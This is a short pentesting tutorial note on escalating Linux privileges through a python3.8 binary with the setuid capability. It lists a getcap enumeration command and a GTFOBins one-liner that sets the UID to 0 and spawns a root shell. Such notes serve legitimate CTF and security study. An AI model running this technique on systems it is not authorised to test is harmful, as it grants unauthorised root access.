---
icon: user-lock
---

# Capabilities (Python3.8) - Linux Privilege Escalation

##Vulnerability Capabilities Python3.8

#### Filtering **capabilities**:

If we filter through the capabilities, Python 3.8 appears:

```bash
getcap -r / 2>/dev/null
```

<figure><img src="../../../.gitbook/assets/image (890).png" alt="" width="554"><figcaption></figcaption></figure>

We use the [gtfobins](https://gtfobins.github.io/#+capabilities) website for help.

```bash
python3.8 -c 'import os; os.setuid(0); os.system("/bin/sh")'
```

<figure><img src="../../../.gitbook/assets/image (891).png" alt=""><figcaption></figcaption></figure>
